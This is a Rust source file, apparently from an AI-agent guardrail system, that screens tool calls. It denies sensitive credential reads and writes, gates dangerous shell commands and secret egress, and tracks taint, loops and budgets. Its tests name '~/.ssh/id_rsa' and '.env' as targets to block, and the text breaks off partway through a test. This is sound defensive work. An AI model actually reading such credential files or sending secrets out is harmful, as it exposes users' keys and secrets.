//! Hooks Bridge 工具拦截与回写处理 (`pre_tool` / `post_tool`)
//!
//! 承载零 DB 快路径与持锁/Storage 慢路径的工具级安全红线、ReadLedger、TokenGuard 与 write-through 分发。

use serde_json::{json, Value};

use crate::api::hooks::AgentHookEngine;
use crate::config::Config;
use crate::hooks::auto_yield::{current_auto_yield, AutoYieldDecision};
use crate::hooks::bridge::extract_step_idx;
use crate::hooks::bridge_clients::BridgeClient;
use crate::hooks::bridge_helpers::{
    append_rx_cache, check_resolved_path_policy, detect_missing_curated_cli_in_command,
    extract_failure_text, extract_payload_exit_code, extract_tool_file_path,
    is_benign_search_no_match, is_pre_tool_noise_path, parse_explicit_text_exit_code,
};
use crate::hooks::{
    apply_watermark_to_policy, ReadLedgerDecision, ReadLedgerRequest, ReadLedgerStore,
    TokenGuardDecision, TokenGuardEngine, TokenGuardPolicy, WatermarkStore,
};
use crate::storage::Storage;

fn extract_payload_model(payload: &Value) -> Option<&str> {
    payload
        .get("model")
        .or_else(|| payload.get("metadata").and_then(|m| m.get("model")))
        .or_else(|| payload.get("payload").and_then(|p| p.get("model")))
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

fn extract_cmd_line(args: &Value) -> &str {
    args.get("CommandLine")
        .or_else(|| args.get("command"))
        .or_else(|| args.get("cmd"))
        .and_then(|v| v.as_str())
        .unwrap_or("")
}

fn extract_session_id(payload: &Value) -> &str {
    payload
        .get("conversationId")
        .or_else(|| payload.get("sessionId"))
        .or_else(|| payload.get("session_id"))
        .and_then(|v| v.as_str())
        .unwrap_or("")
}

fn decision_allow(overwrite: Option<Value>) -> Value {
    match overwrite {
        Some(ow) => json!({ "decision": "allow", "overwrite": ow }),
        None => json!({ "decision": "allow" }),
    }
}

fn decision_deny(reason: impl Into<String>) -> Value {
    json!({ "decision": "deny", "reason": reason.into() })
}

fn decision_ask(reason: impl Into<String>) -> Value {
    json!({ "decision": "ask", "reason": reason.into() })
}

fn is_write_tool(lower: &str) -> bool {
    matches!(
        lower,
        "write_file"
            | "edit_file"
            | "replace_file_content"
            | "multi_replace_file_content"
            | "apply_patch"
    )
}

fn is_shell_tool(lower: &str) -> bool {
    matches!(
        lower,
        "run_command" | "bash" | "shell" | "exec" | "execute_command"
    )
}

fn check_budget_guard(cfg: &Config, _payload: &Value, sid: &str) -> Option<Value> {
    let bg_cfg = cfg.runtime.budget_guard_config();
    let d = crate::hooks::budget_guard::check_budget(cfg, &bg_cfg, sid);
    match d.level {
        crate::hooks::budget_guard::BudgetLevel::Ask => d.message.map(decision_ask),
        // Warn 统一由 PostToolUse 按节流节奏写入 rx_cache，避免 PRE+POST 双重刷屏
        crate::hooks::budget_guard::BudgetLevel::Warn
        | crate::hooks::budget_guard::BudgetLevel::Ok => None,
    }
}

fn record_guardrails_post_success(
    cfg: &Config,
    payload: &Value,
    sid: &str,
    mapped_lower: &str,
    args: &Value,
) {
    let lb_cfg = cfg.runtime.loop_breaker_config();
    let vg_mode = cfg.runtime.verify_gate_mode_parsed();
    if is_write_tool(mapped_lower) {
        let fpath = extract_tool_file_path(args);
        if !fpath.is_empty() {
            if let Some(d) = crate::hooks::loop_breaker::record_file_edit(cfg, &lb_cfg, sid, fpath)
            {
                append_rx_cache(payload, &d.reason);
            }
            crate::hooks::verify_gate::record_code_edit(cfg, vg_mode, sid, fpath);
        }
    } else if is_shell_tool(mapped_lower) {
        let cmd = extract_cmd_line(args);
        if !cmd.trim().is_empty() {
            let is_v = crate::hooks::verify_gate::is_verification_command(cmd);
            crate::hooks::loop_breaker::record_command_outcome(cfg, &lb_cfg, sid, cmd, true, is_v);
            crate::hooks::verify_gate::record_command_result(cfg, vg_mode, sid, cmd, true);
        }
    }
    let bg_cfg = cfg.runtime.budget_guard_config();
    let bd = crate::hooks::budget_guard::record_tool_outcome(cfg, &bg_cfg, sid, mapped_lower, true);
    if bd.level == crate::hooks::budget_guard::BudgetLevel::Warn && bd.should_notify {
        if let Some(ref msg) = bd.message {
            append_rx_cache(payload, msg);
        }
    }
}

fn record_guardrails_post_failure(
    cfg: &Config,
    payload: &Value,
    sid: &str,
    mapped_lower: &str,
    args: &Value,
    err_text: &str,
) {
    crate::hooks::session_taint::record_failed_output_taint(cfg, sid, mapped_lower, err_text);
    if is_shell_tool(mapped_lower) {
        let cmd = extract_cmd_line(args);
        if !cmd.trim().is_empty() {
            let lb_cfg = cfg.runtime.loop_breaker_config();
            let is_v = crate::hooks::verify_gate::is_verification_command(cmd);
            if let Some(d) = crate::hooks::loop_breaker::record_command_outcome(
                cfg, &lb_cfg, sid, cmd, false, is_v,
            ) {
                append_rx_cache(payload, &d.reason);
            }
        }
    }
    let bg_cfg = cfg.runtime.budget_guard_config();
    let bd = crate::hooks::budget_guard::record_tool_outcome(cfg, &bg_cfg, sid, mapped_lower, false);
    if bd.level == crate::hooks::budget_guard::BudgetLevel::Warn && bd.should_notify {
        if let Some(ref msg) = bd.message {
            append_rx_cache(payload, msg);
        }
    }
}

fn deny_non_object_args() -> Value {
    decision_deny("[agent-body 阻断] 工具 args 非对象格式，已按 fail-closed 拦截")
}

fn deny_sensitive_path(path: &str, desc: &str, is_read: bool) -> Value {
    let reason = if is_read {
        format!(
            "[agent-body 阻断] 🛑 [CRITICAL · 安全红线] 检测到敏感凭据读取目标 `{}` ({})；禁止直接读取私钥或凭据原文。",
            path, desc
        )
    } else {
        format!(
            "[agent-body 阻断] 🛑 [CRITICAL · 安全红线] 检测到高危系统/凭据写入目标 `{}` ({})；禁止直接修改。",
            path, desc
        )
    };
    decision_deny(reason)
}

fn map_token_guard_fast(
    client: BridgeClient,
    tname: &str,
    args: &Value,
    policy: &TokenGuardPolicy,
) -> Option<Value> {
    match TokenGuardEngine::evaluate(tname, args, policy) {
        TokenGuardDecision::Pass => Some(decision_allow(None)),
        TokenGuardDecision::Overwrite {
            overwrite,
            suggestion,
            mechanism,
            estimated_saved_bytes,
            ..
        } => {
            crate::hooks::telemetry_sink::record_token_guard_best_effort(
                client.as_str(),
                tname,
                mechanism,
                estimated_saved_bytes,
                "rewritten",
                &suggestion,
            );
            Some(decision_allow(Some(overwrite)))
        }
        TokenGuardDecision::Deny { .. } => None,
    }
}

fn resolve_effective_policy(
    payload: &Value,
    cfg: &Config,
    watermark_store: &WatermarkStore,
) -> TokenGuardPolicy {
    let base_policy = TokenGuardPolicy::from_config(cfg);
    let conv_id = payload
        .get("conversationId")
        .and_then(|v| v.as_str())
        .unwrap_or("");
    let transcript_path = payload.get("transcriptPath").and_then(|v| v.as_str());
    let wm = watermark_store.evaluate(conv_id, transcript_path, &base_policy);
    if let Some(ref hint) = wm.transition_hint {
        append_rx_cache(payload, hint);
    }
    apply_watermark_to_policy(&base_policy, wm.tier)
}

pub(super) fn try_pre_tool_fast(
    client: BridgeClient,
    payload: &Value,
    cfg: &Config,
    ledger_store: &ReadLedgerStore,
    watermark_store: &WatermarkStore,
) -> Option<Value> {
    let model = extract_payload_model(payload);
    let yield_decision = current_auto_yield(client.as_str(), model);
    try_pre_tool_fast_with_yield(
        client,
        payload,
        cfg,
        ledger_store,
        watermark_store,
        &yield_decision,
    )
}

pub(crate) fn try_pre_tool_fast_with_yield(
    client: BridgeClient,
    payload: &Value,
    cfg: &Config,
    ledger_store: &ReadLedgerStore,
    watermark_store: &WatermarkStore,
    yield_decision: &AutoYieldDecision,
) -> Option<Value> {
    let tc = payload.get("toolCall")?;
    let tname = tc.get("name").and_then(|v| v.as_str()).unwrap_or("");
    let mapped = crate::hooks::bridge_clients::map_tool_name(tname);
    let lower = mapped.trim().to_ascii_lowercase();
    let args = match tc.get("args") {
        Some(v) if v.is_object() => v,
        Some(_) => {
            if matches!(lower.as_str(), "write_file" | "edit_file" | "run_command") {
                return Some(deny_non_object_args());
            }
            return None;
        }
        None => return None,
    };
    let cwd = payload.get("cwd").and_then(|v| v.as_str());

    // 若环境变量显式绑定了数字员工，则写/执行操作跳过 fast path，交由 slow path 做持久化租约校验
    if matches!(lower.as_str(), "write_file" | "edit_file" | "run_command" | "bash" | "exec")
        && crate::body::employee_lease::resolve_bound_employee_ref(None).is_some()
    {
        return None;
    }

    match lower.as_str() {
        "write_file" | "edit_file" => {
            let path = extract_tool_file_path(args);
            if path.is_empty() {
                return None;
            }
            // B/C 安全红线：敏感/高危写入路径绝不可受 A 层让位影响
            if let Some(desc) = check_resolved_path_policy(path, cwd, false) {
                return Some(deny_sensitive_path(path, desc, false));
            }
            if is_pre_tool_noise_path(path) {
                return Some(decision_allow(None));
            }
            let sid = extract_session_id(payload);
            if let Some(esc) =
                crate::hooks::session_taint::evaluate_pre_write_taint_escalation(cfg, sid, path)
            {
                return Some(decision_ask(esc.reason));
            }
            let lb_cfg = cfg.runtime.loop_breaker_config();
            if let Some(d) = crate::hooks::loop_breaker::check_pre_tool(
                cfg,
                &lb_cfg,
                sid,
                &lower,
                None,
                Some(path),
            ) {
                return Some(decision_ask(d.reason));
            }
            if let Some(ask) = check_budget_guard(cfg, payload, sid) {
                return Some(ask);
            }
            None
        }
        "read_file" | "view_file" | "read" => {
            let read_path = extract_tool_file_path(args);
            if read_path.contains("/tmp/distill/") || read_path.contains("\\tmp\\distill\\") {
                crate::feedback::issue_flywheel::record_friction_signal_best_effort(
                    "distill_reread",
                    client.as_str(),
                    tname,
                    "distill_fallback_read",
                    "distill_log_reread",
                );
            }
            // B/C 安全红线：敏感凭据路径（~/.ssh、.env 等）绝不可受 A 层让位影响
            if let Some(desc) = check_resolved_path_policy(read_path, cwd, true) {
                return Some(deny_sensitive_path(read_path, desc, true));
            }
            if let Some(ask) = check_budget_guard(cfg, payload, extract_session_id(payload)) {
                return Some(ask);
            }
            if yield_decision.yield_token_guard && yield_decision.yield_read_ledger {
                return Some(decision_allow(None));
            }
            let policy = resolve_effective_policy(payload, cfg, watermark_store);
            let upstream_ow = if yield_decision.yield_token_guard {
                None
            } else {
                match TokenGuardEngine::evaluate(tname, args, &policy) {
                    TokenGuardDecision::Deny { .. } => return None,
                    TokenGuardDecision::Overwrite {
                        overwrite,
                        suggestion,
                        mechanism,
                        estimated_saved_bytes,
                        ..
                    } => {
                        crate::hooks::telemetry_sink::record_token_guard_best_effort(
                            client.as_str(),
                            tname,
                            mechanism,
                            estimated_saved_bytes,
                            "rewritten",
                            &suggestion,
                        );
                        Some(overwrite)
                    }
                    TokenGuardDecision::Pass => None,
                }
            };
            if yield_decision.yield_read_ledger {
                return Some(decision_allow(upstream_ow));
            }

            let conv_id = payload
                .get("conversationId")
                .and_then(|v| v.as_str())
                .unwrap_or("");
            let agent_id = payload.get("agentId").and_then(|v| v.as_str());
            let transcript_path = payload.get("transcriptPath").and_then(|v| v.as_str());
            let step_idx = extract_step_idx(payload);

            let ledger_decision = ledger_store.evaluate_pre_read_for_client(
                &ReadLedgerRequest {
                    conversation_id: conv_id,
                    agent_id,
                    transcript_path,
                    cwd,
                    step_idx,
                    args,
                    upstream_overwrite: upstream_ow.as_ref(),
                    policy: &policy,
                },
                client,
            );
            let bpl = crate::hooks::token_audit::ESTIMATED_BYTES_PER_LINE;
            match ledger_decision {
                ReadLedgerDecision::DenyDuplicate {
                    reason,
                    saved_lines,
                    covered_summary,
                } => {
                    crate::hooks::telemetry_sink::record_read_ledger_best_effort(
                        client.as_str(),
                        tname,
                        "deny_duplicate",
                        (saved_lines as u64).saturating_mul(bpl),
                        "denied",
                        &covered_summary,
                    );
                    Some(decision_deny(reason))
                }
                ReadLedgerDecision::TrimOverlap {
                    overwrite,
                    saved_lines,
                    orig_range,
                    trimmed_range,
                } => {
                    crate::hooks::telemetry_sink::record_read_ledger_best_effort(
                        client.as_str(),
                        tname,
                        "trim_overlap",
                        (saved_lines as u64).saturating_mul(bpl),
                        "hit",
                        &format!(
                            "L{}~{}->L{}~{}",
                            orig_range.0, orig_range.1, trimmed_range.0, trimmed_range.1
                        ),
                    );
                    Some(decision_allow(Some(overwrite)))
                }
                ReadLedgerDecision::AllowRecord {
                    effective_overwrite,
                    outline_hint,
                    range,
                    saved_bytes,
                } => {
                    if let Some(hint) = outline_hint {
                        append_rx_cache(payload, &hint);
                        let (action_kind, outcome) = if saved_bytes > 0 {
                            ("cross_session_reuse", "truncated")
                        } else {
                            ("outline_hint", "injected")
                        };
                        crate::hooks::telemetry_sink::record_read_ledger_best_effort(
                            client.as_str(),
                            tname,
                            action_kind,
                            saved_bytes,
                            outcome,
                            &format!("L{}~{}", range.0, range.1),
                        );
                    }
                    Some(decision_allow(effective_overwrite.or(upstream_ow)))
                }
                ReadLedgerDecision::Pass => Some(decision_allow(upstream_ow)),
            }
        }
        "grep_search" | "find_by_name" | "grep" | "glob" => {
            if yield_decision.yield_token_guard {
                return Some(decision_allow(None));
            }
            let policy = resolve_effective_policy(payload, cfg, watermark_store);
            map_token_guard_fast(client, tname, args, &policy)
        }
        "run_command" | "bash" | "exec" => {
            let cmd = extract_cmd_line(args);
            if cmd.trim().is_empty() {
                return Some(decision_allow(None));
            }
            // B/C 安全红线：shell_guard 危险命令与明文密钥外发拦截绝不可受 A 层让位影响
            if crate::hooks::shell_guard::analyze_shell_command(cmd, cwd).requires_guard()
                || crate::hooks::shell_guard::is_egress_command_with_plaintext_secret(cmd)
            {
                return None;
            }
            // B/C 安全红线：CaMeL 会话污点提级绝不可受 A 层让位影响
            let sid = extract_session_id(payload);
            if let Some(esc) = crate::hooks::session_taint::evaluate_pre_command_taint_escalation(
                cfg, sid, cmd,
            ) {
                return Some(decision_ask(esc.reason));
            }
            let lb_cfg = cfg.runtime.loop_breaker_config();
            if let Some(d) = crate::hooks::loop_breaker::check_pre_tool(
                cfg,
                &lb_cfg,
                sid,
                &lower,
                Some(cmd),
                None,
            ) {
                return Some(decision_ask(d.reason));
            }
            let vg_mode = cfg.runtime.verify_gate_mode_parsed();
            let vg_dec = crate::hooks::verify_gate::evaluate_pre_commit_or_push(cfg, vg_mode, sid, cmd);
            if let Some(msg) = vg_dec.message {
                if vg_dec.action == crate::hooks::verify_gate::VerifyGateAction::Block {
                    return Some(decision_deny(msg));
                }
                append_rx_cache(payload, &msg);
            }
            if let Some(ask) = check_budget_guard(cfg, payload, sid) {
                return Some(ask);
            }
            if let Some((bin, alt)) = detect_missing_curated_cli_in_command(cmd) {
                return Some(decision_deny(format!(
                    "[agent-body 工具预检] 宿主机 PATH 未安装 `{}`，已拦截避免 exit=127 失败；请改用 `{}`。",
                    bin, alt
                )));
            }
            if let Some(tip) = crate::hooks::procedural_playbook::lookup_pre_command_host_tip_cached(
                cfg, sid, cmd, cwd,
            ) {
                append_rx_cache(payload, &tip);
            }
            if yield_decision.yield_token_guard && yield_decision.yield_distill {
                return Some(decision_allow(None));
            }
            let mut policy = resolve_effective_policy(payload, cfg, watermark_store);
            if yield_decision.yield_distill {
                policy.distill_enabled = false;
            }
            match TokenGuardEngine::evaluate(tname, args, &policy) {
                TokenGuardDecision::Pass => Some(decision_allow(None)),
                TokenGuardDecision::Overwrite {
                    overwrite,
                    suggestion,
                    mechanism,
                    estimated_saved_bytes,
                    ..
                } => {
                    if yield_decision.yield_token_guard
                        && mechanism != crate::hooks::token_guard::MECH_DISTILL
                    {
                        return Some(decision_allow(None));
                    }
                    if yield_decision.yield_distill
                        && mechanism == crate::hooks::token_guard::MECH_DISTILL
                    {
                        return Some(decision_allow(None));
                    }
                    crate::hooks::telemetry_sink::record_token_guard_best_effort(
                        client.as_str(),
                        tname,
                        mechanism,
                        estimated_saved_bytes,
                        "rewritten",
                        &suggestion,
                    );
                    Some(decision_allow(Some(overwrite)))
                }
                TokenGuardDecision::Deny { .. } => {
                    if yield_decision.yield_token_guard {
                        Some(decision_allow(None))
                    } else {
                        None
                    }
                }
            }
        }
        _ => Some(decision_allow(None)),
    }
}

pub(super) fn handle_pre_tool_with_storage(
    payload: &Value,
    cfg: &Config,
    storage: &Storage,
) -> Value {
    let tc = payload.get("toolCall").cloned().unwrap_or_else(|| json!({}));
    let tname = tc.get("name").and_then(|v| v.as_str()).unwrap_or("run_command");
    let mut args = tc.get("args").cloned().unwrap_or_else(|| json!({}));
    let cwd = payload.get("cwd").and_then(|v| v.as_str());
    let mapped_tname = crate::hooks::bridge_clients::map_tool_name(tname);
    let lower = mapped_tname.trim().to_ascii_lowercase();
    if !args.is_object() {
        if matches!(lower.as_str(), "write_file" | "edit_file" | "run_command") {
            return deny_non_object_args();
        }
        return decision_allow(None);
    }
    if matches!(lower.as_str(), "write_file" | "edit_file") {
        let path = extract_tool_file_path(&args).to_string();
        if path.is_empty() {
            return decision_deny(
                "[agent-body 阻断] 写入/编辑工具缺失目标路径字段，已按 fail-closed 拦截",
            );
        }
        if let Some(desc) = check_resolved_path_policy(&path, cwd, false) {
            return deny_sensitive_path(&path, desc, false);
        }
        if is_pre_tool_noise_path(&path) {
            return decision_allow(None);
        }
        if args.get("path").is_none() {
            if let Some(obj) = args.as_object_mut() {
                obj.insert("path".to_string(), json!(path));
            }
        }
    } else if matches!(lower.as_str(), "read_file" | "view_file" | "read") {
        let read_path = extract_tool_file_path(&args).to_string();
        if !read_path.is_empty() {
            if let Some(desc) = check_resolved_path_policy(&read_path, cwd, true) {
                return deny_sensitive_path(&read_path, desc, true);
            }
        }
    } else if matches!(lower.as_str(), "run_command" | "bash" | "exec") {
        let cmd = extract_cmd_line(&args).to_string();
        if let Some(port) = crate::hooks::shell_guard::extract_listen_port(&cmd) {
            if args.get("port").is_none() {
                if let Some(obj) = args.as_object_mut() {
                    obj.insert("port".to_string(), json!(port));
                }
            }
        }
        if args.get("command").is_none() {
            if let Some(obj) = args.as_object_mut() {
                obj.insert("command".to_string(), json!(cmd));
            }
        }
    }

    let ident = crate::hooks::bridge_clients::payload_agent_identity(payload);
    let caller_agent = (!ident.agent_id.is_empty()).then_some(ident.agent_id.as_str());
    let caller_session = (!ident.session_id.is_empty()).then_some(ident.session_id.as_str());
    let caller_subagent = payload
        .get("agentId")
        .or_else(|| payload.get("agent_id"))
        .and_then(|v| v.as_str());
    if matches!(lower.as_str(), "write_file" | "edit_file" | "run_command" | "bash" | "exec") {
        let lease_gate = crate::body::employee_lease::check_bound_employee_lease_gate(
            storage,
            caller_agent,
            &lower,
            true,
        );
        if let crate::body::employee_lease::EmployeeLeaseGateOutcome::Deny { reason, .. } =
            lease_gate
        {
            return decision_deny(format!("[agent-body 阻断] {reason}"));
        }
    }

    let engine = AgentHookEngine::new(storage.clone());
    let res = engine.pre_tool_call_with_subagent(
        tname,
        &args,
        cfg.effective_runtime_mode(),
        &cfg.runtime.shadow_primary,
        caller_agent,
        caller_session,
        cwd,
        caller_subagent,
    );

    if !res.allowed {
        let reason = res
            .warnings
            .into_iter()
            .chain(res.suggestions)
            .collect::<Vec<_>>()
            .join(" ; ");
        if res.concurrency_mode == "TOKEN_GUARD" {
            let ev = crate::hooks::telemetry_sink::HookTelemetryEvent {
                kind: "token_guard".to_string(),
                brain_client: ident.client.clone(),
                tool_name: tname.to_string(),
                action_kind: "guard_deny".to_string(),
                raw_bytes: 0,
                out_bytes: 0,
                saved_bytes: 0,
                est_tokens_saved: 0,
                exit_code: None,
                outcome: "denied".to_string(),
                detail: crate::hooks::prescription::truncate_utf8_bytes(&reason, 240),
            };
            crate::hooks::telemetry_sink::record_hook_telemetry_with_storage_best_effort(
                storage, &ev,
            );
        }
        let msg = if reason.is_empty() {
            "[agent-body 阻断] 命中安全/协作锁策略".to_string()
        } else {
            format!("[agent-body 阻断] {}", reason)
        };
        return decision_deny(msg);
    }
    if let Some(msg) = res.subagent_contention_warning {
        return json!({
            "decision": "ask",
            "reason": format!("[agent-body 同会话协作锁冲突] {}", msg)
        });
    }
    if res.has_warnings {
        let reason = res
            .warnings
            .into_iter()
            .chain(res.suggestions)
            .collect::<Vec<_>>()
            .join(" ; ");
        return json!({
            "decision": "ask",
            "reason": format!("[agent-body 风险预警] {}", reason)
        });
    }
    if let Some(agent_id) = caller_agent {
        let coord = crate::coordination::CoordinationEngine::new(storage.provider().clone());
        let expiring = coord.check_expiring_session_locks(agent_id, caller_session);
        if !expiring.is_empty() {
            let summary = expiring
                .into_iter()
                .map(|n| {
                    format!(
                        "{}({}:{}, 剩{}s)",
                        n.lock_id, n.resource_type, n.resource_id, n.remaining_seconds
                    )
                })
                .collect::<Vec<_>>()
                .join(", ");
            append_rx_cache(
                payload,
                &format!(
                    "⏳ [协作锁临期] {}，请及时调用 body_state(action='locks', lock_action='renew') 续期或释放",
                    summary
                ),
            );
        }
    }
    if matches!(lower.as_str(), "write_file" | "edit_file") {
        let path = extract_tool_file_path(&args);
        let eff_session = caller_session.unwrap_or_else(|| extract_session_id(payload));
        if let Some(esc) = crate::hooks::session_taint::evaluate_pre_write_taint_escalation(
            cfg,
            eff_session,
            path,
        ) {
            return decision_ask(esc.reason);
        }
        let lb_cfg = cfg.runtime.loop_breaker_config();
        if let Some(d) = crate::hooks::loop_breaker::check_pre_tool(
            cfg,
            &lb_cfg,
            eff_session,
            &lower,
            None,
            Some(path),
        ) {
            return decision_ask(d.reason);
        }
        if let Some(ask) = check_budget_guard(cfg, payload, eff_session) {
            return ask;
        }
        let _snap = crate::hooks::undo_checkpoint::capture_pre_write_snapshot_for_payload(
            cfg,
            eff_session,
            path,
            cwd,
            tname,
            payload,
        );
        if let Some(hint) = crate::hooks::preflight_edit::lookup_pre_edit_reactive_hint(
            cfg,
            storage,
            eff_session,
            path,
            cwd,
        ) {
            append_rx_cache(payload, &hint);
        }
    } else if matches!(lower.as_str(), "run_command" | "bash" | "exec") {
        let cmd = extract_cmd_line(&args);
        let eff_session = caller_session.unwrap_or_else(|| extract_session_id(payload));
        if let Some(esc) = crate::hooks::session_taint::evaluate_pre_command_taint_escalation(
            cfg,
            eff_session,
            cmd,
        ) {
            return decision_ask(esc.reason);
        }
        let lb_cfg = cfg.runtime.loop_breaker_config();
        if let Some(d) = crate::hooks::loop_breaker::check_pre_tool(
            cfg,
            &lb_cfg,
            eff_session,
            &lower,
            Some(cmd),
            None,
        ) {
            return decision_ask(d.reason);
        }
        let vg_mode = cfg.runtime.verify_gate_mode_parsed();
        let vg_dec = crate::hooks::verify_gate::evaluate_pre_commit_or_push(cfg, vg_mode, eff_session, cmd);
        if let Some(msg) = vg_dec.message {
            if vg_dec.action == crate::hooks::verify_gate::VerifyGateAction::Block {
                return decision_deny(msg);
            }
            append_rx_cache(payload, &msg);
        }
        if let Some(ask) = check_budget_guard(cfg, payload, eff_session) {
            return ask;
        }
        if let Some(tip) = crate::hooks::procedural_playbook::lookup_pre_command_host_tip(
            cfg,
            storage,
            eff_session,
            cmd,
            cwd,
        ) {
            append_rx_cache(payload, &tip);
        }
    }
    decision_allow(res.overwrite)
}

pub(super) fn try_post_tool_fast(
    cfg: &Config,
    payload: &Value,
    ledger_store: &ReadLedgerStore,
) -> Option<Value> {
    if extract_failure_text(payload).is_some() {
        return None;
    }
    let tc = payload.get("toolCall")?;
    let tname = tc
        .get("name")
        .or_else(|| tc.get("toolName"))
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    let args = tc.get("args")?;
    let conv_id = extract_session_id(payload);
    let cwd = payload.get("cwd").and_then(|v| v.as_str());
    let mapped_lower = crate::hooks::bridge_clients::map_tool_name(&tname)
        .trim()
        .to_ascii_lowercase();
    crate::hooks::session_taint::observe_post_tool_taint(cfg, conv_id, &mapped_lower, args, cwd);
    if matches!(
        mapped_lower.as_str(),
        "write_file" | "edit_file" | "replace_file_content" | "multi_replace_file_content" | "apply_patch"
    ) {
        let fpath = extract_tool_file_path(args);
        if !fpath.is_empty() {
            crate::hooks::cognitive_loop::note_file_edited_for_pending_failures(
                cfg, conv_id, fpath,
            );
        }
    } else if matches!(
        mapped_lower.as_str(),
        "run_command" | "bash" | "shell" | "exec" | "execute_command"
    ) {
        let cmd = extract_cmd_line(args);
        if crate::hooks::cognitive_loop::has_matching_pending_failure(cfg, conv_id, cmd) {
            return None;
        }
    }
    let out = crate::hooks::write_through::try_post_tool_fast_dispatch(
        &tname,
        args,
        conv_id,
        cwd,
        extract_step_idx(payload),
        ledger_store,
    );
    if out.is_some() {
        record_guardrails_post_success(cfg, payload, conv_id, &mapped_lower, args);
    }
    out
}

pub(super) fn handle_post_tool_with_storage(
    cfg: &Config,
    payload: &Value,
    storage: &Storage,
) -> Value {
    handle_post_tool_with_storage_and_ledger(cfg, payload, storage, &ReadLedgerStore::default_host())
}

pub(super) fn handle_post_tool_with_storage_and_ledger(
    cfg: &Config,
    payload: &Value,
    storage: &Storage,
    ledger_store: &ReadLedgerStore,
) -> Value {
    let tc = payload.get("toolCall").cloned().unwrap_or_else(|| json!({}));
    let tname = tc.get("name").and_then(|v| v.as_str()).unwrap_or("run_command");
    let raw_args = tc.get("args").cloned().unwrap_or_else(|| json!({}));

    let conv_id = extract_session_id(payload);
    let cwd = payload.get("cwd").and_then(|v| v.as_str());
    let step_idx = extract_step_idx(payload);

    if let Some(err_text) = extract_failure_text(payload) {
        let mapped_lower = crate::hooks::bridge_clients::map_tool_name(tname)
            .trim()
            .to_ascii_lowercase();
        if matches!(
            mapped_lower.as_str(),
            "run_command" | "bash" | "shell" | "exec" | "execute_command"
        ) {
            let cmd = extract_cmd_line(&raw_args);
            let exit_code = extract_payload_exit_code(payload)
                .or_else(|| parse_explicit_text_exit_code(&err_text));
            if is_benign_search_no_match(cmd, exit_code, &err_text) {
                return json!({});
            }
        }
        let file_path = extract_tool_file_path(&raw_args);
        record_guardrails_post_failure(cfg, payload, conv_id, &mapped_lower, &raw_args, &err_text);
        let mut body_args = serde_json::Map::new();
        if let Some(cmd) = raw_args
            .get("CommandLine")
            .or_else(|| raw_args.get("command"))
            .and_then(|v| v.as_str())
        {
            if !cmd.is_empty() {
                body_args.insert("command".to_string(), json!(cmd));
            }
        }
        if !file_path.is_empty() {
            body_args.insert("path".to_string(), json!(file_path));
        }
        let body_args_val = Value::Object(body_args);
        let rx = crate::hooks::OptimisticFailureDiagnoser::diagnose(
            storage,
            tname,
            &body_args_val,
            &err_text,
        );
        let diag_code = rx.as_ref().map(|r| r.failure_kind.as_str());
        crate::hooks::failure_taxonomy::record_classified_failure_with_storage(storage, "bridge_tool", tname, diag_code, &err_text);
        if !file_path.is_empty()
            && matches!(
                mapped_lower.as_str(),
                "read_file"
                    | "view_file"
                    | "read"
                    | "edit_file"
                    | "write_file"
                    | "replace_file_content"
                    | "multi_replace_file_content"
            )
        {
            ledger_store.invalidate_path(conv_id, file_path, cwd, step_idx);
        }
        if matches!(
            mapped_lower.as_str(),
            "run_command" | "bash" | "shell" | "exec" | "execute_command"
        ) {
            let cmd = extract_cmd_line(&raw_args);
            crate::hooks::cognitive_loop::record_command_failure(cfg, conv_id, cmd, &err_text);
        }
        if let Some(rx) = rx {
            let mode_str = crate::hooks::ConcurrencyPolicyClassifier::classify(tname, &body_args_val)
                .mode
                .as_str();
            crate::hooks::prescription::handle_bridge_aopcc_failure(
                storage,
                conv_id,
                &mapped_lower,
                tname,
                mode_str,
                &rx,
            );
        } else {
            let engine = AgentHookEngine::new(storage.clone());
            drop(engine.post_tool_call_with_error(tname, &body_args_val, false, Some(&err_text)));
        }
        return json!({});
    }

    let mapped_lower = crate::hooks::bridge_clients::map_tool_name(tname)
        .trim()
        .to_ascii_lowercase();
    if matches!(
        mapped_lower.as_str(),
        "write_file" | "edit_file" | "replace_file_content" | "multi_replace_file_content" | "apply_patch"
    ) {
        let fpath = extract_tool_file_path(&raw_args);
        if !fpath.is_empty() {
            crate::hooks::cognitive_loop::note_file_edited_for_pending_failures(
                cfg, conv_id, fpath,
            );
        }
    } else if matches!(
        mapped_lower.as_str(),
        "run_command" | "bash" | "shell" | "exec" | "execute_command"
    ) {
        let cmd = extract_cmd_line(&raw_args);
        if crate::hooks::cognitive_loop::distill_resolved_failure(cfg, storage, conv_id, cmd, cwd)
            .is_some()
        {
            // Error->Fix 经验记忆已自动写入 active 存储
        }
    }

    let _reports = crate::hooks::write_through::handle_post_tool_write_through(
        tname,
        &raw_args,
        conv_id,
        cwd,
        step_idx,
        storage,
        ledger_store,
    );
    let _captured =
        crate::session::ephemeral_ledger::capture_from_post_tool(tname, &raw_args, conv_id, cwd);
    crate::hooks::session_taint::observe_post_tool_taint(cfg, conv_id, &mapped_lower, &raw_args, cwd);
    crate::hooks::prescription::handle_bridge_aopcc_success(storage, conv_id, &mapped_lower, tname);
    record_guardrails_post_success(cfg, payload, conv_id, &mapped_lower, &raw_args);
    json!({})
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::hooks::auto_yield::evaluate_auto_yield;
    use std::fs;
    use tempfile::TempDir;

    fn test_stores(dir: &TempDir) -> (ReadLedgerStore, WatermarkStore) {
        (
            ReadLedgerStore::with_dir(dir.path().join("ledger")),
            WatermarkStore::with_dir(dir.path().join("watermark")),
        )
    }

    fn write_large_file(dir: &TempDir, name: &str, lines: usize) -> String {
        let path = dir.path().join(name);
        let content = (1..=lines)
            .map(|i| format!("line {i}: payload content for testing slicing\n"))
            .collect::<String>();
        fs::write(&path, content).unwrap();
        path.to_string_lossy().into_owned()
    }

    #[test]
    fn yield_all_never_bypasses_sensitive_read_or_shell_guard() {
        let tmp = TempDir::new().unwrap();
        let (ledger, wm) = test_stores(&tmp);
        let cfg = Config::default();
        let yield_all = evaluate_auto_yield(Some("all"), "claude", Some("claude-sonnet-4-5"));
        assert!(yield_all.yield_token_guard && yield_all.yield_read_ledger && yield_all.yield_distill);

        // 敏感路径读取仍必须 fail-closed deny
        for sensitive in ["~/.ssh/id_rsa", "/tmp/project/.env"] {
            let payload = json!({
                "toolCall": { "name": "read_file", "args": { "Path": sensitive } }
            });
